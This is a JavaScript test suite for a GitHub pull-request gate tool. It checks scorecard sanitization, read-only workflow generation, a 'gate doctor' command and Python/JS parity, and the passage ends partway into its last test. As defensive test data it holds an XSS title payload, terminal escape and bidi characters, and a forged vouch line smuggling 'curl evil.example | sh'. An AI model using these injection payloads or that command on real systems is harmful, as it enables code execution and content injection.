// Wave 76 lane 3: the read-only, fork-safe Action (`valun gate init --read-only`), the unified gate's Job Summary
// scorecard (renderGateScorecardMarkdown; the Action's runner is Python: scripts/gh_action_runner.py), the commit-pinned
// `/valun vouch <head_sha>` and `valun gate doctor`. The Python half is
// python/tests/test_wave76_action_summary_and_doctor.py; each runs the other runtime live for parity.
import test from 'node:test';
import assert from 'node:assert/strict';
import {spawn, spawnSync} from 'node:child_process';
import fs from 'node:fs';
import http from 'node:http';
import os from 'node:os';
import path from 'node:path';
import {fileURLToPath} from 'node:url';
import * as api from '../src/index.js';
import {
  GATE_SCORECARD_PROTOCOL, GATE_DOCTOR_PROTOCOL, renderGateScorecardMarkdown, analyzeGateWorkflow, gateDoctorReport,
  formatGateDoctorTerminal,
} from '../src/gh.js';
import {
  GATE_ACTION_RELEASE_COMMITS, gateActionReleasePin, gateActionReleaseOf, renderUnifiedGateActionWorkflow, parseVouchedTd,
} from '../src/gate.js';
import {checkDiffLocal} from '../src/security_scan.js';
import {runCli} from '../src/cli.js';

const ROOT = fileURLToPath(new URL('../../', import.meta.url));
const PYTHON_SRC = path.join(ROOT, 'python', 'src');
const PKG_VERSION = JSON.parse(fs.readFileSync(path.join(ROOT, 'js', 'package.json'), 'utf8')).version;
const HEAD = '0123456789abcdef0123456789abcdef01234567';
const SHA_0918 = '554369ee8a1ab948be6f591c238dcd65d574cf79';
const SHA_0919 = '2635df2b07c05760a7f2aaff901f3f6931019ef2';
const SHA_0920 = '0326e0c1d841488f1aa69bb26e642189006b0408';
const SHA_0921 = '5fd775e1b95e53bf236e8766fa16838ceca8a61c';
const SHA_0922 = 'f01a21ab826d1d47649562c462f1af309f0f4625';
const SHA_0923 = 'b678e3cdb928d518a541e8d71f4a6907ba344c44';
const SHA_0924 = '13d3b687f44fed649bf17822bca8b32073813e6b';
const SHA_0925 = '2b2fd255ad370ab13847bb01b910c239e911c3c9';
const SHA_0926 = '8453335ea726b73ecc3d45bd6932dadd1c61e193';
const SHA_0927 = '9ecb95cb4b42876bb1175097fe7d410faf3af119';
const SHA_0928 = 'ed5e6f91367b2517675ce1da6b2e6c2dd6181537';
const SHA_0929 = 'cbfa875021e3a5c1a0e04d39e005b30b78fbb218';
const ch = String.fromCharCode;
const ESC = ch(0x1b), BEL = ch(0x07), RLO = ch(0x202e), CSI8 = ch(0x9b);
const HOSTILE_TITLE = `feat: <img src=x onerror=alert(1)> [pwn](https://evil.example/p) @octocat \`tick\` | pipe ${ESC}[31mred `
  + `${ESC}]8;;https://evil.example${BEL}link ${RLO}gnp.exe\nsecond line`;
const INJECTION = ['<img', 'onerror', '](', '@octocat', 'https://evil', '<script', ESC, BEL, RLO];
const CLEAN = 'diff --git a/src/util.py b/src/util.py\n--- a/src/util.py\n+++ b/src/util.py\n@@ -1 +1,2 @@\n def a(): return 1\n+def b(): return 2\n';

const newFileDiff = (rel, text) => {
  const lines = text.replace(/\n$/, '').split('\n');
  return `diff --git a/${rel} b/${rel}\nnew file mode 100644\n--- /dev/null\n+++ b/${rel}\n@@ -0,0 +1,${lines.length} @@\n${lines.map(l => `+${l}\n`).join('')}`;
};
/** The scorecard without its code spans and its fenced /valun vouch block: what GitHub renders as Markdown. */
const outsideCode = md => md.replace(/```text\n\/valun vouch [0-9a-f]{40}\n```/g, '').replace(/`[^`\n]*`/g, '');

function python(code, input = '', options = {}) {
  const r = spawnSync(process.env.PYTHON || 'python', ['-B', '-c', code], {
    cwd: options.cwd ?? ROOT, input, encoding: 'utf8', timeout: 120_000, windowsHide: true, maxBuffer: 16 * 1024 * 1024,
    env: {...process.env, PYTHONPATH: PYTHON_SRC, PYTHONDONTWRITEBYTECODE: '1', PYTHONIOENCODING: 'utf-8', ...(options.env ?? {})},
  });
  assert.ifError(r.error);
  return r;
}

const PY_CLI = 'import io, json, sys, contextlib\nfrom valun import cli\nargs = json.loads(sys.stdin.read())\n'
  + 'out, err = io.StringIO(), io.StringIO()\n'
  + 'with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):\n'
  + '    try:\n        code = cli.main(args)\n    except SystemExit as e:\n        code = e.code\n'
  + 'sys.stdout.write(json.dumps({"code": code, "out": out.getvalue(), "err": err.getvalue()}))\n';

function pyCli(args, cwd) {
  const r = python(PY_CLI, JSON.stringify(args), {cwd});
  assert.equal(r.status, 0, r.stderr);
  return JSON.parse(r.stdout);
}

async function cli(args, cwd, extra = {}) {
  const out = [], err = [];
  const code = await runCli(args, {cwd, out: s => out.push(s), err: s => err.push(s), ...extra});
  return {code, out: out.join('\n'), err: err.join('\n')};
}

function tempDir(t) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'valun-w76-'));
  t.after(() => fs.rmSync(dir, {recursive: true, force: true}));
  return dir;
}

function gitRepo(dir, origin = 'https://github.com/Acme/Widgets.git') {
  fs.mkdirSync(path.join(dir, '.git'), {recursive: true});
  fs.writeFileSync(path.join(dir, '.git', 'config'), `[core]\n\tbare = false\n[remote "origin"]\n\turl = ${origin}\n`);
}

// A link to a folder: a symbolic link, else (Windows without the privilege) a junction, which needs none.
function dirLink(t, target, link) {
  try {
    fs.symlinkSync(target, link, process.platform === 'win32' ? 'junction' : 'dir');
    return true;
  } catch {
    t.skip('symbolic links are not available here');
    return false;
  }
}

const HOSTILE_CARD = {
  protocol: GATE_SCORECARD_PROTOCOL, repo: 'acme/repo', pr_number: 42, title: HOSTILE_TITLE, author: 'new|comer`x',
  author_association: 'NONE', head_sha: HEAD, policy_mode: 'advisory', decision: 'needs_endorsement_or_bond', check_passes: true,
  evaluation_mode: 'offline', comment_status: 'skipped_readonly_token', slop: {detected: false, score: 0, reasons: ['<b>x</b>']},
  xray: {overall_verdict: 'blocked_security', risk_grade: 'C', risk_score: 35, signal_count: 1, rules_checked: 14,
    signals: [{rule: 'curl_pipe_shell', severity: 'critical', file: `scripts/<script>a\`b|c${RLO}.sh`, line: 2, diff_line: 9,
      remediation: 'Download [it](https://evil.example) <b>then</b> @octocat verify'},
    {rule: 'made_up_rule', severity: 'high', file: null, line: null, diff_line: 4, remediation: '[x](https://evil.example) @octocat'}],
    secret_findings: ['aws|key'], hunk_problems: [{rule: 'trojan_source_bidi', path: `p${RLO}q.py`, line: 3}]},
  standing: {bond_action: 'bond_or_vouch_required', scope_reasons: ['touches_vouch_list'], vouched_by: null},
  vouch_td: {file: '.github/VOUCHED.td', ref: 'main', fetch: 'loaded', status: 'unlisted', vouched_count: 3, denounced_count: 1,
    list_sha256: '000f58f1e2c56d3762bc1903d3963652f942c1198a07c0af772969f09c26b005'},
  workflow_paths: ['.github/workflows/evil.yml'], truncated_diff: true, vouch_command: `/valun vouch ${HEAD}`,
  gate_sha256: 'ab'.repeat(32), diff_sha256: 'cd'.repeat(32),
};

test('Wave 76 scorecard: every untrusted text is a code span, so no HTML, link, image or @mention can render', () => {
  const md = renderGateScorecardMarkdown(HOSTILE_CARD);
  assert.ok(md.startsWith('## GitBills PR Gate Scorecard\n'));
  const outside = outsideCode(md);
  for (const bad of INJECTION) assert.ok(!outside.includes(bad), JSON.stringify(bad));
  for (const raw of [ESC, BEL, RLO, CSI8]) assert.ok(!md.includes(raw), JSON.stringify(raw));
  assert.match(md, /\[U\+202E\]/);
  assert.ok(md.includes("`feat: <img src=x onerror=alert(1)> [pwn](https://evil.example/p) @octocat 'tick' / pipe "));
  for (const line of md.split('\n').filter(l => l.startsWith('| '))) assert.equal(line.split('|').length - 1, 4, line);
  assert.ok(md.includes('| Security X-Ray | grade `C` | risk 35/100, 1 signal(s) from 14 rules, verdict `blocked_security` |'));
  // A known rule's fix comes from the 14-rule table, never from the card; any other text stays a code span.
  assert.ok(md.includes("- `curl_pipe_shell` (`critical`) in `scripts/<script>a'b/c[U+202E].sh` line 2: Download the script to a "
    + 'file\\, verify a pinned checksum or signature\\, then run it\\; never pipe a download into a shell\\.'));
  assert.ok(md.includes('- `made_up_rule` (`high`) (diff line 4): `[x](https://evil.example) @octocat`'));
  assert.ok(!md.includes('<b>then</b>'));
  assert.ok(md.includes(`\`\`\`text\n/valun vouch ${HEAD}\n\`\`\``));
  assert.ok(md.includes("No pull request comment was posted: the token is read-only (HTTP 403, as on a fork's `pull_request` run)"));
  // A forged vouch line never reaches the fenced block.
  const forged = renderGateScorecardMarkdown({...HOSTILE_CARD, vouch_command: '/valun vouch 0123; curl evil.example | sh'});
  assert.ok(!forged.includes('```'));
  assert.equal(renderGateScorecardMarkdown(null), renderGateScorecardMarkdown({}));
});

test('Wave 76 parity: Python renders the same scorecard, analysis, doctor report and terminal text', () => {
  const workflows = [
    'on: pull_request\npermissions: read-all\njobs:\n  g:\n    steps:\n    - uses: fitzss/valun-open@main\n      with: {mode: unified-gate}\n',
    `"on":\n  - pull_request_target\npermissions: {contents: read, pull-requests: write, contents: write}\njobs:\n  g:\n    steps:\n`
      + '      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n'
      + `      - uses: 'FitzSS/Valun-Open@${SHA_0918.toUpperCase()}' # v0.9.18\n        with:\n          post-comment: "true"\n`,
    'on: [push, pull_request]\njobs:\n  a:\n    permissions: write-all\n    steps:\n      - run: |\n          uses: fitzss/valun-open@v1\n'
      + '      - uses: fitzss/valun-open@v0.9.17 # note\n',
    `${ch(0xfeff)}on: pull_request\njobs:\n  j:\n    permissions: {}\n    steps:\n      - uses: fitzss/valun-open@v0.9.18\n        with:\n          post-comment: 'true'\n`,
  ];
  const reports = [
    {repo: 'acme/widgets', repoSource: 'git_remote', workflows: workflows.map((text, k) => ({path: `.github/workflows/w${k}.yml`, text})),
      vouchedTd: {path: '.github/VOUCHED.td', size: 20, text: `mitchellh\n-badguy\nx${ch(0x200b)}y\n`},
      codeowners: {path: '.github/CODEOWNERS', text: '* @Alice @org/team bob@example.com\n'}},
    {repo: null, repoSource: 'not_a_checkout', workflows: [{path: `.github/workflows/${ESC}[2J.yml`, skipped: 'symlink'}],
      vouchedTd: {path: 'VOUCHED.td', size: 300000, error: 'too_large'}, codeowners: {path: 'CODEOWNERS', error: 'symlink'},
      server: {origin: 'https://valun.tech', reachable: false, error: 'unreachable'}},
  ];
  const cards = [{}, HOSTILE_CARD, {...HOSTILE_CARD, xray: {error: 'invalid_diff'}, vouch_td: {file: 'VOUCHED.td', ref: 'main', fetch: 'not_found'}}];
  const js = {
    workflows: workflows.map(analyzeGateWorkflow),
    cards: cards.map(renderGateScorecardMarkdown),
    reports: reports.map(r => { const rep = gateDoctorReport(r); return {rep, term: formatGateDoctorTerminal(rep)}; }),
  };
  const r = python([
    'import json, sys',
    'from valun import gh as g',
    'd = json.loads(sys.stdin.buffer.read().decode("utf-8"))',
    'def rep(r):',
    '    x = g.gate_doctor_report(repo=r.get("repo"), repo_source=r.get("repoSource", "not_a_checkout"), workflows=r.get("workflows", []),',
    '                             workflows_note=r.get("workflowsNote"), vouched_td=r.get("vouchedTd"), codeowners=r.get("codeowners"),',
    '                             server=r.get("server"))',
    '    return {"rep": x, "term": g.format_gate_doctor_terminal(x)}',
    'out = {"workflows": [g.analyze_gate_workflow(w) for w in d["workflows"]], "cards": [g.render_gate_scorecard_markdown(c) for c in d["cards"]],',
    '       "reports": [rep(r) for r in d["reports"]]}',
    'sys.stdout.buffer.write(json.dumps(out, ensure_ascii=True).encode("ascii"))',
  ].join('\n'), JSON.stringify({workflows, cards, reports}));
  assert.equal(r.status, 0, r.stderr);
  assert.deepEqual(JSON.parse(r.stdout), JSON.parse(JSON.stringify(js)));
  // The analysis reads what GitHub reads: a block scalar hides no step, a quoted "on" key and flow mappings count.
  assert.deepEqual(js.workflows[2].steps.map(s => [s.job, s.ref, s.pin, s.release]), [['a', 'v0.9.17', 'tag', '0.9.17']]);
  assert.deepEqual([js.workflows[1].triggers, js.workflows[1].steps[0].checkout_head, js.workflows[1].steps[0].release],
    [['pull_request_target'], true, '0.9.18']);
  assert.equal(js.workflows[0].steps[0].mode, 'unified-gate');
});

const PY_RUNNER = `
import io, json, os, sys
sys.path.insert(0, os.path.join(os.environ['VALUN_ROOT'], 'scripts'))
import gh_action_runner as runner
from valun import gh as vgh
d = json.loads(sys.stdin.read())

class Gh:
    has_token = True
    def __init__(self):
        self.posted = []
    def get_pull_request(self, repo, number):
        return d['pr']
    def get_pull_request_diff(self, repo, number):
        return d['diff']
    def list_issue_comments(self, repo, number, page=1, per_page=100):
        return []
    def post_issue_comment(self, repo, number, body):
        if d['deny']:
            raise vgh.GitHubError('forbidden', 'GitHub answered 403: Resource not accessible by integration', 403)
        self.posted.append(body)
        return {'html_url': 'x'}
    def request(self, method, path, body=None):
        raise vgh.GitHubError('not_found', 'GitHub answered 404: Not Found', 404)

with open(d['env']['GITHUB_EVENT_PATH'], 'w', encoding='utf-8') as f:
    json.dump({'pull_request': d['pr'], 'repository': {'full_name': 'acme/repo', 'default_branch': 'main'}}, f)
log = io.StringIO()
rc = runner.main(env=d['env'], out=log, gh_client=Gh())
sys.stdout.write(json.dumps({'rc': rc, 'log': log.getvalue()}))
`;

function runAction(t, {title = 'feat: add helper', diff = CLEAN, deny = false, post = 'false', policy = 'advisory', summaryPath = null} = {}) {
  const dir = tempDir(t);
  const env = {
    INPUT_MODE: 'unified-gate', INPUT_PAYEE: 'valun-auditor', INPUT_SERVER: 'offline', INPUT_POLICY_MODE: policy,
    INPUT_FAIL_ON_SLOP: 'true', INPUT_POST_COMMENT: post, GITHUB_REPOSITORY: 'acme/repo',
    GITHUB_EVENT_PATH: path.join(dir, 'event.json'), GITHUB_OUTPUT: path.join(dir, 'outputs.txt'),
    GITHUB_STEP_SUMMARY: summaryPath ?? path.join(dir, 'summary.md'),
  };
  if (!summaryPath) fs.writeFileSync(env.GITHUB_STEP_SUMMARY, '');
  const pr = {number: 42, title, body: 'A small change.', user: {login: 'newcomer', type: 'User'}, author_association: 'NONE',
    head: {sha: HEAD}, base: {repo: {full_name: 'acme/repo', default_branch: 'main'}}};
  const r = python(PY_RUNNER, JSON.stringify({env, pr, diff, deny}), {env: {VALUN_ROOT: ROOT}});
  assert.equal(r.status, 0, r.stderr);
  const {rc, log} = JSON.parse(r.stdout);
  const outputs = {};
  const lines = fs.readFileSync(env.GITHUB_OUTPUT, 'utf8').split('\n');
  for (let i = 0; i < lines.length; i++) {
    const at = lines[i].indexOf('<<');
    if (at < 0) continue;
    const [name, delim] = [lines[i].slice(0, at), lines[i].slice(at + 2)];
    const end = lines.indexOf(delim, i + 1);
    outputs[name] = lines.slice(i + 1, end).join('\n');
    i = end;
  }
  const summary = fs.existsSync(env.GITHUB_STEP_SUMMARY) && fs.statSync(env.GITHUB_STEP_SUMMARY).isFile()
    ? fs.readFileSync(env.GITHUB_STEP_SUMMARY, 'utf8') : null;
  return {rc, log, outputs, summary, json: JSON.parse(outputs['summary-json'])};
}

test('Wave 76 Action (Python runner): the Job Summary scorecard on read-only, advisory and enforce runs', t => {
  for (const [post, policy, rc] of [['false', 'advisory', 0], ['false', 'enforce', 1], ['true', 'advisory', 0]]) {
    const run = runAction(t, {post, policy});
    assert.equal(run.rc, rc, `${post} ${policy}: ${run.log}`);
    assert.ok(run.summary.startsWith('## GitBills PR Gate Scorecard\n'));
    assert.ok(run.summary.includes('| Security X-Ray | grade `A` | risk 0/100, 0 signal(s) from 14 rules, verdict `clean` |'));
    assert.ok(run.summary.includes(`\`\`\`text\n/valun vouch ${HEAD}\n\`\`\``));
    assert.deepEqual([run.outputs['security-grade'], run.json.step_summary], ['A', 'written']);
  }
  const hostile = runAction(t, {title: HOSTILE_TITLE});
  const outside = outsideCode(hostile.summary);
  for (const bad of INJECTION) assert.ok(!outside.includes(bad), JSON.stringify(bad));
  assert.ok(!hostile.summary.includes(ESC) && !hostile.summary.includes(RLO));
});

test('Wave 76 Action (Python runner): a 403 on a fork\'s read-only token is a note pointing at the Job Summary, never a crash', t => {
  const run = runAction(t, {post: 'true', deny: true});
  assert.equal(run.rc, 0, run.log);
  assert.deepEqual([run.json.comment_status, run.json.comment_error], ['skipped_readonly_token', null]);
  assert.ok(!/Traceback|::error::/.test(run.log), run.log);
  assert.match(run.log, /::notice::valun unified-gate: no pull request comment \(the token is read-only: HTTP 403, as on a fork's pull_request run\); the GitBills PR Gate Scorecard is in this run's Job Summary/);
  assert.ok(run.summary.includes('No pull request comment was posted: the token is read-only (HTTP 403'));
  assert.equal(runAction(t, {post: 'true', deny: true, policy: 'enforce'}).rc, 1);   // enforce still decides; it never crashes
});

test('Wave 76 Action (Python runner): a linked GITHUB_STEP_SUMMARY is refused and nothing lands behind it', t => {
  const dir = tempDir(t);
  const target = path.join(dir, 'target');
  fs.mkdirSync(target);
  const link = path.join(dir, 'summary-link');
  if (!dirLink(t, target, link)) return;
  const run = runAction(t, {summaryPath: link});
  assert.equal(run.rc, 0, run.log);
  assert.equal(run.json.step_summary, 'refused_symlink');
  assert.deepEqual(fs.readdirSync(target), []);
  assert.match(run.log, /::warning::valun: GITHUB_STEP_SUMMARY is a symbolic link; the Job Summary was not written/);
});

test('Wave 76 gate init --read-only: pull_request, no write permission, commit-pinned, Grade A in the Diff X-Ray', async t => {
  const dir = tempDir(t);
  gitRepo(dir);
  const r = await cli(['gate', 'init', '--read-only', '--json'], dir);
  assert.equal(r.code, 0, r.err);
  const j = JSON.parse(r.out);
  const pin = gateActionReleasePin(PKG_VERSION);
  assert.deepEqual([j.read_only, j.action_ref, j.action_version, j.repo], [true, `fitzss/valun-open@${pin.sha}`, pin.version, 'acme/widgets']);
  assert.equal(j.workflow_yaml, renderUnifiedGateActionWorkflow({repo: 'acme/widgets', version: pin.version, readOnly: true, actionSha: pin.sha}));
  assert.match(j.workflow_yaml, /^on:\n {2}pull_request:\n {4}types: \[opened, edited, synchronize, reopened\]\n\npermissions:\n {2}contents: read\n {2}pull-requests: read\n$/m);
  assert.ok(j.workflow_yaml.includes(`        uses: fitzss/valun-open@${pin.sha} # v${pin.version}\n`));
  assert.ok(j.workflow_yaml.includes("          post-comment: 'false'\n"));
  for (const absent of ['pull_request_target', 'issue_comment', ': write', 'write-all', 'secrets.', 'actions/checkout']) {
    assert.ok(!j.workflow_yaml.includes(absent), absent);
  }
  const graded = checkDiffLocal({diff: newFileDiff('.github/workflows/valun-gate.yml', j.workflow_yaml)});
  assert.deepEqual([graded.security.risk_grade, graded.security.risk_score, graded.security.signal_count, graded.overall_verdict],
    ['A', 0, 0, 'clean']);
  // The default workflow is unchanged: tag-pinned, which the X-Ray grades B; --action-sha makes it A too.
  const plain = JSON.parse((await cli(['gate', 'init', '--json'], dir)).out);
  assert.deepEqual(Object.keys(plain).sort(), ['maintainer', 'min_bond_units', 'mode', 'protocol', 'readme_badge_markdown', 'repo',
    'repo_source', 'vouch_file', 'workflow_path', 'workflow_yaml']);
  const tagged = checkDiffLocal({diff: newFileDiff('.github/workflows/valun-gate.yml', plain.workflow_yaml)});
  assert.deepEqual([tagged.security.risk_grade, tagged.security.signals.map(s => s.rule)], ['B', ['unpinned_github_action']]);
  const shaPinned = JSON.parse((await cli(['gate', 'init', '--json', '--action-sha', SHA_0918.toUpperCase()], dir)).out);
  assert.deepEqual([shaPinned.read_only, shaPinned.action_version], [false, '0.9.18']);
  assert.equal(checkDiffLocal({diff: newFileDiff('.github/workflows/valun-gate.yml', shaPinned.workflow_yaml)}).security.risk_grade, 'A');
  for (const [args, message] of [[['--read-only', '--standalone'], /--read-only needs --mode action/],
    [['--action-sha', 'abc123'], /--action-sha must be the full 40-hex commit SHA/],
    [['--action-sha', SHA_0918, '--mode', 'standalone'], /--action-sha needs --mode action/]]) {
    const bad = await cli(['gate', 'init', ...args], dir);
    assert.equal(bad.code, 2, args.join(' '));
    assert.match(bad.err, message);
  }
  // A CLI older than every recorded release cannot guess a pin.
  const old = await cli(['gate', 'init', '--read-only'], dir, {pkgVersion: '0.9.16'});
  assert.equal(old.code, 2);
  assert.match(old.err, /knows no release commit at or below it: pass --action-sha/);
  assert.deepEqual(GATE_ACTION_RELEASE_COMMITS, {'0.9.17': '2ab4b3cf9a5a002b8f1db7f65a9e5a8df2bdd6fb', '0.9.18': SHA_0918, '0.9.19': SHA_0919,
    '0.9.20': SHA_0920, '0.9.21': SHA_0921, '0.9.22': SHA_0922, '0.9.23': SHA_0923, '0.9.24': SHA_0924, '0.9.25': SHA_0925, '0.9.26': SHA_0926,
    '0.9.27': SHA_0927, '0.9.28': SHA_0928, '0.9.29': SHA_0929});
  assert.equal(gateActionReleaseOf(SHA_0918), '0.9.18');
  assert.equal(gateActionReleaseOf(SHA_0919), '0.9.19');
  assert.equal(gateActionReleaseOf(SHA_0920), '0.9.20');
  assert.equal(gateActionReleaseOf(SHA_0921), '0.9.21');
  assert.equal(gateActionReleaseOf(SHA_0922), '0.9.22');
  assert.equal(gateActionReleaseOf(SHA_0923), '0.9.23');
  assert.equal(gateActionReleaseOf(SHA_0924), '0.9.24');
  assert.equal(gateActionReleaseOf(SHA_0925), '0.9.25');
  assert.equal(gateActionReleaseOf(SHA_0926), '0.9.26');
  assert.equal(gateActionReleaseOf(SHA_0927), '0.9.27');
  assert.equal(gateActionReleaseOf(SHA_0928), '0.9.28');
  assert.equal(gateActionReleaseOf(SHA_0929), '0.9.29');
  assert.deepEqual(gateActionReleasePin('0.9.22'), {version: '0.9.22', sha: SHA_0922});
  assert.deepEqual(gateActionReleasePin('0.9.23'), {version: '0.9.23', sha: SHA_0923});
  assert.deepEqual(gateActionReleasePin('0.9.24'), {version: '0.9.24', sha: SHA_0924});
  assert.deepEqual(gateActionReleasePin('0.9.25'), {version: '0.9.25', sha: SHA_0925});
  assert.deepEqual(gateActionReleasePin('0.9.26'), {version: '0.9.26', sha: SHA_0926});
  assert.deepEqual(gateActionReleasePin('0.9.27'), {version: '0.9.27', sha: SHA_0927});
  assert.deepEqual(gateActionReleasePin('0.9.28'), {version: '0.9.28', sha: SHA_0928});
  assert.deepEqual(gateActionReleasePin('0.9.29'), {version: '0.9.29', sha: SHA_0929});
  // The 0.9.30 release (which cannot name its own commit) pins 0.9.29 by commit.
  assert.deepEqual(gateActionReleasePin('0.9.30'), {version: '0.9.29', sha: SHA_0929});
});

test('Wave 76 parity: the Python CLI prints the same read-only workflow', async t => {
  const dir = tempDir(t);
  gitRepo(dir);
  fs.mkdirSync(path.join(dir, '.github'));
  fs.writeFileSync(path.join(dir, '.github', 'VOUCHED.td'), 'mitchellh\n');
  const lf = s => s.replace(/\r\n/g, '\n').replace(/\n$/, '');
  for (const args of [['gate', 'init', '--read-only', '--json'], ['gate', 'init', '--read-only'],
    ['gate', 'init', '--read-only', '--action-sha', SHA_0918, '--json'], ['gate', 'init', '--read-only', '--write']]) {
    const js = await cli(args, dir);
    const written = args.includes('--write') ? fs.readFileSync(path.join(dir, '.github', 'workflows', 'valun-gate.yml'), 'utf8') : null;
    const py = pyCli(args, dir);
    assert.equal(py.code, js.code, args.join(' '));
    if (args.includes('--json')) assert.deepEqual(JSON.parse(py.out), JSON.parse(js.out));
    else if (args.includes('--write')) {
      assert.deepEqual(lf(py.out).split('\n').slice(1), lf(js.out).split('\n').slice(1));
      assert.equal(fs.readFileSync(path.join(dir, '.github', 'workflows', 'valun-gate.yml'), 'utf8'), written);
    } else {
      assert.equal(lf(py.out), lf(js.out));
      assert.equal(lf(py.err), lf(js.err));
    }
  }
});

test('Wave 76 gate doctor: uninitialized, clean SHA-pinned, tag-pinned and VOUCHED.td repositories', async t => {
  const base = tempDir(t);
  const doc = async (dir, ...args) => {
    const r = await cli(['gate', 'doctor', '--json', ...args], dir);
    return {code: r.code, report: JSON.parse(r.out)};
  };
  const uninit = path.join(base, 'uninit');
  gitRepo(uninit);
  let {code, report} = await doc(uninit);
  assert.deepEqual([code, report.protocol, report.repo, report.grade, report.next_commands],
    [0, GATE_DOCTOR_PROTOCOL, 'acme/widgets', 'not_initialized', ['valun gate init --read-only --write']]);
  const text = await cli(['gate', 'doctor'], uninit);
  assert.equal(text.code, 0);
  assert.ok(text.out.startsWith('Valun gate doctor (valun-gate-doctor/1): acme/widgets - not_initialized\n'));

  const clean = path.join(base, 'clean');
  gitRepo(clean);
  fs.mkdirSync(path.join(clean, '.github'));
  fs.writeFileSync(path.join(clean, '.github', 'VOUCHED.td'), '# trusted\nmitchellh\nalice\n-slopbot spam\n');
  fs.writeFileSync(path.join(clean, '.github', 'CODEOWNERS'), '* @Alice @org/team bob@example.com\n/docs/ @carol\n');
  assert.equal((await cli(['gate', 'init', '--read-only', '--write'], clean)).code, 0);
  ({code, report} = await doc(clean));
  assert.deepEqual([code, report.grade, report.next_commands], [0, 'healthy', []]);
  assert.deepEqual([...new Set(report.checks.map(c => c.status))], ['pass']);
  assert.deepEqual(report.vouched_td, {path: '.github/VOUCHED.td', status: 'ok', vouched_count: 2, denounced_count: 1,
    list_sha256: parseVouchedTd('# trusted\nmitchellh\nalice\n-slopbot spam\n').list_sha256});
  assert.deepEqual(report.codeowners, {path: '.github/CODEOWNERS', status: 'ok', individual_owners: 2});

  const tagged = path.join(base, 'tagged');
  gitRepo(tagged);
  assert.equal((await cli(['gate', 'init', '--write'], tagged)).code, 0);
  ({code, report} = await doc(tagged));
  assert.deepEqual([code, report.grade], [0, 'needs_attention']);
  const pin = report.checks.find(c => c.id === 'workflow.pin');
  assert.equal(pin.status, 'warn');
  assert.ok(pin.detail.includes(`fitzss/valun-open@v${PKG_VERSION} is a tag pin`));
  assert.ok(pin.detail.includes(`uses: fitzss/valun-open@${SHA_0929} # v0.9.29`));
  assert.deepEqual(report.next_commands, [`valun gate init --action-sha ${SHA_0929} --write`]);

  // A VOUCHED.td the Action would refuse fails the doctor (exit 1).
  fs.writeFileSync(path.join(clean, '.github', 'VOUCHED.td'), Buffer.alloc(262_145, 0x23));
  ({code, report} = await doc(clean));
  assert.deepEqual([code, report.grade, report.vouched_td.status], [1, 'misconfigured', 'too_large']);
  fs.writeFileSync(path.join(clean, '.github', 'VOUCHED.td'), Buffer.from([0xff, 0xfe, 0x6d, 0x00]));
  assert.equal((await doc(clean)).report.vouched_td.status, 'utf16');
});

test('Wave 76 gate doctor: a linked .github is not read, flags are strict, terminal text is sanitized', async t => {
  const dir = tempDir(t);
  gitRepo(dir);
  for (const args of [['--bogus'], ['--offline', '--server', 'https://valun.tech'], ['--server', 'http://evil.example'],
    ['--server', 'https://valun.tech/path'], ['--cwd', path.join(dir, 'missing')], ['--cwd'], ['--server', '--json']]) {
    const r = await cli(['gate', 'doctor', ...args], dir);
    assert.equal(r.code, 2, args.join(' '));
  }
  assert.equal((await cli(['gate', 'doctor', '--offline'], dir)).code, 0);
  const report = gateDoctorReport({repo: 'acme/widgets', repoSource: 'git_remote', workflows: [
    {path: `.github/workflows/${ESC}[2J${ESC}]8;;https://evil.example${BEL}x${RLO}.yml`, text: 'on: pull_request\njobs:\n  j:\n    steps:\n      - uses: fitzss/valun-open@v0.9.18\n'},
    {path: `.github/workflows/${CSI8}2J.yml`, skipped: 'symlink'}]});
  const terminal = formatGateDoctorTerminal(report);
  for (const raw of [ESC, BEL, RLO, CSI8]) {
    assert.ok(!terminal.includes(raw), JSON.stringify(raw));
    assert.ok(!JSON.stringify(report).includes(raw), JSON.stringify(raw));
  }
  assert.match(terminal, /\[U\+202E\]/);
  const outside = path.join(dir, '..', `${path.basename(dir)}-outside`);
  fs.mkdirSync(path.join(outside, 'workflows'), {recursive: true});
  t.after(() => fs.rmSync(outside, {recursive: true, force: true}));
  fs.writeFileSync(path.join(outside, 'workflows', 'g.yml'), `on: pull_request\npermissions: write-all\njobs:\n  g:\n    steps:\n      - uses: fitzss/valun-open@${SHA_0918}\n`);
  fs.writeFileSync(path.join(outside, 'VOUCHED.td'), 'mitchellh\n');
  if (!dirLink(t, outside, path.join(dir, '.github'))) return;
  const r = await cli(['gate', 'doctor', '--json'], dir);
  const linked = JSON.parse(r.out);
  assert.equal(r.code, 0);
  assert.deepEqual(linked.checks.filter(c => c.id === 'workflow.file').map(c => [c.path, c.detail]),
    [['.github/workflows', 'is a symbolic link: not read here']]);
  assert.deepEqual([linked.workflows, linked.vouched_td.status], [[], 'symlink']);
});

test('Wave 76 parity: the Python CLI doctor prints the same JSON and terminal text', async t => {
  const base = tempDir(t);
  const scenarios = [];
  const uninit = path.join(base, 'uninit');
  gitRepo(uninit, 'git@github.com:Acme/Uninit.git');
  scenarios.push(uninit);
  const clean = path.join(base, 'clean');
  gitRepo(clean);
  fs.mkdirSync(path.join(clean, '.github'));
  fs.writeFileSync(path.join(clean, '.github', 'VOUCHED.td'), `mitchellh\n-badguy\nzed${ch(0x200b)}x\n`);
  fs.writeFileSync(path.join(clean, 'CODEOWNERS'), '* @alice\n');
  await cli(['gate', 'init', '--read-only', '--write'], clean);
  scenarios.push(clean);
  const tagged = path.join(base, 'tagged');
  gitRepo(tagged, 'https://gitlab.com/acme/widgets.git');
  await cli(['gate', 'init', '--repo', 'acme/widgets', '--write'], tagged);
  fs.writeFileSync(path.join(tagged, '.github', 'workflows', 'other.yaml'),
    '"on": [pull_request]\njobs:\n  x:\n    permissions: {contents: read, issues: write}\n    steps:\n    - uses: FitzSS/Valun-Open@main\n      with: {post-comment: "true"}\n');
  scenarios.push(tagged);
  const plain = path.join(base, 'plain');
  fs.mkdirSync(plain);
  scenarios.push(plain);
  for (const dir of scenarios) {
    for (const args of [['gate', 'doctor', '--json'], ['gate', 'doctor']]) {
      const js = await cli(args, dir);
      const py = pyCli(args, dir);
      assert.equal(py.code, js.code, `${dir} ${args.join(' ')}`);
      assert.equal(py.out.replace(/\r\n/g, '\n').replace(/\n$/, ''), js.out, `${dir} ${args.join(' ')}`);
    }
  }
});

test('Wave 76 gate doctor --server: one bounded GET of /pilot/v1/info, the same answer in both CLIs', async t => {
